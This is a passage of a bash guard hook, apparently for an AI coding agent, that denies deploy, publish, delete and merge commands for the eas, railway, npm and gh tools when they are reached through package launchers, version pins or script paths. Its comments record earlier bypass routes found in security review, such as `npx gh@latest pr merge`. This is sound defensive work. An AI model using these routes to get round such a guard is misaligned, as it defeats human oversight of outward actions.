# CLI ships via Homebrew/apt/direct download, not npm) — nothing to gate for
# that axis. Carve-out stays on the read-only VERB, never the package token:
# `npx eas-cli --version`/`npx eas-cli update:list` match no verb alternation
# below and stay allowed, by construction — no special-casing needed.
#
# GH FAMILY IS A DELIBERATE, DOCUMENTED OVER-DENIAL, not carve-out parity.
# The bare-position gh checks above carry real nuance (the `gh pr merge
# --auto` carve-out, the `gh pr create/comment` --repo-only gate, the
# `gh api` mutating-method-only gate) built on machinery (CLAUSE=, occurrence
# counters, _out_max_count) this section deliberately does not touch — see
# the `_OUT_POS_PREFIX_LP` header comment for why. Replicating that nuance
# here would mean re-deriving it against a second prefix grammar: exactly the
# occurrence-ambiguity-guard-applied-selectively and
# widening-is-monotone-on-a-boolean-read-not-on-a-count failure modes this
# file has already paid for once each. Instead: ANY gated gh subcommand
# reached through a launcher or a path — INCLUDING an otherwise-carved-out
# `--auto`/no-`--repo` shape — DENIES unconditionally. This repo's own
# sanctioned gh usage (the /todo automerge pipeline's own
# `gh pr merge <n> --auto --squash --delete-branch`, and PR creation, which
# this project's CLAUDE.md directs through the GitHub MCP tools rather than a
# raw `gh` invocation) never goes through a launcher or a path, so the
# over-denial has no reachable cost. Pinned as a deliberate choice, not a
# residual: `gh pr merge --auto` reached via `npx`/`npm exec`/a path DENIES,
# where the bare-position form ALLOWS.
# Each group below needs its binary name (or `update:`) as one run of letters in $WORDS_SCAN:
# every regex spells it as a literal alternative (`(eas|eas-cli)`, `(railway|@railway/cli)`,
# `npm`, and `update:(preview|production)` in all three of the last group), so a match is
# impossible without that substring, in any case. The groups whose name is absent are skipped
# without their greps (2026-12-06): each grep compiles a regex of several KB, about 25 ms, and
# these 19 were 0.4 s of the 0.9 s every `gh api` call paid. No verdict moves (verdict-diff).
_out_scan_has() {  # $1=literal -> 0 when $WORDS_SCAN holds it, any case; nocasematch restored
  local _r=1 _n=0
  shopt -q nocasematch && _n=1
  shopt -s nocasematch
  [[ $WORDS_SCAN == *"$1"* ]] && _r=0
  [ "$_n" = 1 ] || shopt -u nocasematch
  return "$_r"
}
if _out_scan_has eas; then
if grep -Eqi "${_OUT_POS_PREFIX_LP}(npm:)?(eas|eas-cli)${_OUT_PKG_VERSION_PIN}${_OUT_DD}${_OUT_SEP}(update|publish|submit)${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN" \
   || grep -Eqi "${_OUT_NPMX_PREFIX}(npm:)?(eas|eas-cli)${_OUT_PKG_VERSION_PIN}${_OUT_NPM_FLAGS}${_OUT_DD}${_OUT_SEP}(update|publish|submit)${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN"; then
  deny "guard-outward-cli: 'eas update/publish/submit' reached through a launcher (npx/npm exec/bunx/bun x|run/pnpm dlx|exec/yarn dlx|exec) or a path-qualified invocation (incl. the 'eas-cli' package spelling) — npm's own resolution for 'npm exec'/'npx' never consults PATH, so a PATH-only wrapper cannot stop this. Same OTA-publish incident class as the bare-command check above. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi
if grep -Eqi "${_OUT_POS_PREFIX_LP}(npm:)?(eas|eas-cli)${_OUT_PKG_VERSION_PIN}${_OUT_DD}${_OUT_SEP}update:(delete|edit|republish|revert-update-rollout|roll-back-to-embedded|rollback)${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN" \
   || grep -Eqi "${_OUT_NPMX_PREFIX}(npm:)?(eas|eas-cli)${_OUT_PKG_VERSION_PIN}${_OUT_NPM_FLAGS}${_OUT_DD}${_OUT_SEP}update:(delete|edit|republish|revert-update-rollout|roll-back-to-embedded|rollback)${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN"; then
  deny "guard-outward-cli: 'eas update:delete/edit/republish/revert-update-rollout/roll-back-to-embedded/rollback' reached through a launcher or a path-qualified invocation (incl. 'eas-cli'). Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi
if grep -Eqi "${_OUT_POS_PREFIX_LP}(npm:)?(eas|eas-cli)${_OUT_PKG_VERSION_PIN}${_OUT_DD}${_OUT_SEP}(channel|branch):(create|edit|delete|rename)${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN" \
   || grep -Eqi "${_OUT_NPMX_PREFIX}(npm:)?(eas|eas-cli)${_OUT_PKG_VERSION_PIN}${_OUT_NPM_FLAGS}${_OUT_DD}${_OUT_SEP}(channel|branch):(create|edit|delete|rename)${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN"; then
  deny "guard-outward-cli: 'eas channel:/branch: create/edit/delete/rename' reached through a launcher or a path-qualified invocation (incl. 'eas-cli'). Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi
if { grep -Eqi "${_OUT_POS_PREFIX_LP}(npm:)?(eas|eas-cli)${_OUT_PKG_VERSION_PIN}${_OUT_DD}${_OUT_SEP}build${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN" \
     || grep -Eqi "${_OUT_NPMX_PREFIX}(npm:)?(eas|eas-cli)${_OUT_PKG_VERSION_PIN}${_OUT_NPM_FLAGS}${_OUT_DD}${_OUT_SEP}build${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN"; } \
   && scan_renderings "${_OUT_FLAG_LEAD}"'--auto-submit'; then
  deny "guard-outward-cli: 'eas build --auto-submit' reached through a launcher or a path-qualified invocation (incl. 'eas-cli'). Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi
fi
if _out_scan_has railway; then
if grep -Eqi "${_OUT_POS_PREFIX_LP}(npm:)?(railway|@railway/cli)${_OUT_PKG_VERSION_PIN}${_OUT_DD}${_OUT_SEP}(up|deploy|redeploy|restart|down|delete|remove|rm|run)${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN" \
   || grep -Eqi "${_OUT_NPMX_PREFIX}(npm:)?(railway|@railway/cli)${_OUT_PKG_VERSION_PIN}${_OUT_NPM_FLAGS}${_OUT_DD}${_OUT_SEP}(up|deploy|redeploy|restart|down|delete|remove|rm|run)${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN"; then
  deny "guard-outward-cli: 'railway up/deploy/redeploy/restart/down/delete/remove/rm/run' reached through a launcher or a path-qualified invocation (incl. the '@railway/cli' package spelling). Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi
if grep -Eqi "${_OUT_POS_PREFIX_LP}(npm:)?(railway|@railway/cli)${_OUT_PKG_VERSION_PIN}${_OUT_DD}${_OUT_SEP}(variable|variables|vars|var)${_OUT_DD}${_OUT_SEP}(set|delete)${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN" \
   || grep -Eqi "${_OUT_NPMX_PREFIX}(npm:)?(railway|@railway/cli)${_OUT_PKG_VERSION_PIN}${_OUT_NPM_FLAGS}${_OUT_DD}${_OUT_SEP}(variable|variables|vars|var)${_OUT_DD}${_OUT_SEP}(set|delete)${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN"; then
  deny "guard-outward-cli: 'railway variable/vars/var set/delete' reached through a launcher or a path-qualified invocation (incl. '@railway/cli'). Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi
if grep -Eqi "${_OUT_POS_PREFIX_LP}(npm:)?(railway|@railway/cli)${_OUT_PKG_VERSION_PIN}${_OUT_DD}${_OUT_SEP}(service|environment)${_OUT_DD}${_OUT_SEP}delete${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN" \
   || grep -Eqi "${_OUT_NPMX_PREFIX}(npm:)?(railway|@railway/cli)${_OUT_PKG_VERSION_PIN}${_OUT_NPM_FLAGS}${_OUT_DD}${_OUT_SEP}(service|environment)${_OUT_DD}${_OUT_SEP}delete${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN"; then
  deny "guard-outward-cli: 'railway service/environment delete' reached through a launcher or a path-qualified invocation (incl. '@railway/cli'). Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi
fi
if _out_scan_has npm; then
if grep -Eqi "${_OUT_POS_PREFIX_LP}npm${_OUT_PKG_VERSION_PIN}${_OUT_NPM_BARE_FLAGS}${_OUT_DD}${_OUT_SEP}${_OUT_NPM_PUBLISH}${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN" \
   || grep -Eqi "${_OUT_NPMX_PREFIX}npm${_OUT_PKG_VERSION_PIN}${_OUT_NPM_BARE_FLAGS}${_OUT_DD}${_OUT_SEP}${_OUT_NPM_PUBLISH}${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN"; then
  deny "guard-outward-cli: 'npm publish' reached through a launcher or a path-qualified invocation. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi
fi
if _out_scan_has update:; then
if grep -Eqi "${_OUT_POS_PREFIX_LP}(npm|pnpm|yarn)${_OUT_PKG_VERSION_PIN}${_OUT_FLAG_RUN}(${_OUT_WS_SCOPE})*(run(-s?c?r?i?p?t?)?|rum|ur|urn)${_OUT_FLAG_RUN}update:(preview|production)${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN" \
   || grep -Eqi "${_OUT_POS_PREFIX_LP}(yarn|pnpm)${_OUT_PKG_VERSION_PIN}${_OUT_FLAG_RUN}(${_OUT_WS_SCOPE_NV})*update:(preview|production)${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN" \
   || grep -Eqi "${_OUT_POS_PREFIX_LP}(node|bun|deno)${_OUT_PKG_VERSION_PIN}${_OUT_FLAG_RUN}((run|task)${_OUT_FLAG_RUN}|--run=)?update:(preview|production)${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN"; then
  deny "guard-outward-cli: 'npm run update:preview/update:production' (and the yarn/pnpm bare-script equivalents) reached through a launcher or a path-qualified invocation. Bypass: ALLOW_OUTWARD_CLI=1 npm run update:preview -- --message \"...\" (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi
fi
# VERSION-PIN on `gh` itself (2026-09-16, round-2 review correction): the
# header comment at GAP 3's definition above originally reasoned "no
# npm-distributed package provides a `gh` binary, so a version-pin axis on gh
# is not a real vector" — that reasoning is about ALIASED PACKAGE names
# (`npx <alias>@version`, where alias resolves to a DIFFERENT binary), and is
# irrelevant here: `gh@latest` pins the version on `gh`'s OWN literal launcher
# spelling (`npx gh@latest ...`), the identical syntax slot `eas@latest`/
# `railway@latest` already cover on the other nine clauses, regardless of
# whether `gh` itself is npm-distributed — npx/npm's version-pin grammar
# applies to ANY token in that position. Measured ALLOW pre-fix: `npx
# gh@latest pr merge 42 --auto`, `npx gh@1.0.0 pr merge 42 --auto`, `npx
# gh@latest api repos/o/r -X POST` — reaching the single highest-value sink
# in this file (an unreviewed, branch-protection-bypassing admin merge).
if grep -Eqi "${_OUT_POS_PREFIX_LP}gh${_OUT_PKG_VERSION_PIN}${_OUT_GH_GLOBALS}${_OUT_SEP}(pr${_OUT_SEP}(merge|create|comment|close|edit|ready|reopen|review|lock|unlock|update-branch|revert)|release${_OUT_SEP}(create|delete|delete-asset|edit|upload)|repo${_OUT_SEP}(create|delete|archive|unarchive|edit|rename|sync|fork)|api)${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN"; then
  deny "guard-outward-cli: a gated 'gh' subcommand reached through a launcher or a path-qualified invocation denies UNCONDITIONALLY — including a shape that carries a carve-out flag (--auto with no --admin/--repo, or pr create/comment with no --repo) in bare command position. This repo's own sanctioned gh usage (the /todo automerge pipeline, and PR creation via the GitHub MCP tools) never goes through a launcher or a path, so this is a deliberate over-denial, not an attempt to re-derive the bare-position carve-out logic against a second grammar. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi

# --- Security-review round-1: ambiguous-target launcher flags (GAP 1) -------
# ANY recognized launcher combined with --package/-p/-c/--call denies
# unconditionally — see the _OUT_LAUNCHER_AMBIG_FLAG header comment above for
# why this cannot be scoped to only the gated packages (the -c/--call value
# is inside a quoted string this guard already blanked as prose elsewhere).
# DO NOT "normalise" this to ${_OUT_OPT_QUAL}. That constant makes the LAUNCHER optional; here
# it is mandatory, because the check is about a launcher carrying an ambiguous target flag.
# Substituting it would fire on any command-position invocation carrying --package/-p/-c/--call.
if grep -Eqi "${_OUT_POS_PREFIX_W}(${_OUT_PATH_PREFIX})?(${_OUT_LAUNCHER})${_OUT_LAUNCHER_AMBIG_FLAG}" <<< "$WORDS_SCAN"; then
  deny "guard-outward-cli: a launcher (npx/npm exec/bunx/bun x|run/pnpm dlx|exec/yarn dlx|exec) combined with --package/-p/-c/--call denies UNCONDITIONALLY — the guard cannot verify the true target from text: --package/-p's value can name any gated package, and -c/--call's argument sits inside a quoted string this guard's own quote-blanking already treats as non-command prose everywhere else. Fail-closed, same as an unparseable .tool_input.command. This also over-denies a benign use (e.g. 'npx -p typescript tsc --version') — checked offline (grep, no network) for this repo's own usage of any of these four flags under a launcher: none found, so no reachable cost here, same 'deliberate, documented over-denial' choice as the gh-family block below. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi

# --- Security-review round-1: package-directory path invocation (GAP 2) -----
# A direct path invocation of a file INSIDE the gated package's own npm
# directory, regardless of the terminal filename (see _OUT_PKGDIR_EASCLI's
# header comment: eas-cli's package.json maps bin: {"eas": "./bin/run"}, so
# the real installed script is named "run", not "eas"/"eas-cli"). No
# _OUT_POS_PREFIX_LP here on purpose — presence of the package directory
# anywhere in the path is what matters, not launcher-or-path composition; an
# optional bare interpreter word (node/bun/deno) is absorbed for free, but is
# NOT required — the bare path alone is already the reachable exploit.
if grep -Eqi "${_OUT_POS_PREFIX_W}${_OUT_OPT_QUAL_CH}(${_OUT_INTERP_WORD})?${_OUT_PKGDIR_EASCLI}${_OUT_DD}${_OUT_SEP}(update|publish|submit)${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN"; then
  deny "guard-outward-cli: a direct path invocation of a script INSIDE the eas-cli npm package directory (e.g. node_modules/eas-cli/bin/run) reached 'update/publish/submit' — eas-cli's own package.json maps bin: {\"eas\": \"./bin/run\"}, so the real installed script's filename is 'run', never 'eas'/'eas-cli', and can't match a literal-binary-name path check. Same OTA-publish incident class as the checks above. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi
if grep -Eqi "${_OUT_POS_PREFIX_W}${_OUT_OPT_QUAL_CH}(${_OUT_INTERP_WORD})?${_OUT_PKGDIR_RAILWAYCLI}${_OUT_DD}${_OUT_SEP}(up|deploy|redeploy|restart|down|delete|remove|rm|run)${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN"; then
  deny "guard-outward-cli: a direct path invocation of a script INSIDE the @railway/cli npm package directory reached a gated railway verb, by the same package.json-bin-mapping gap as eas-cli above. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi

allow
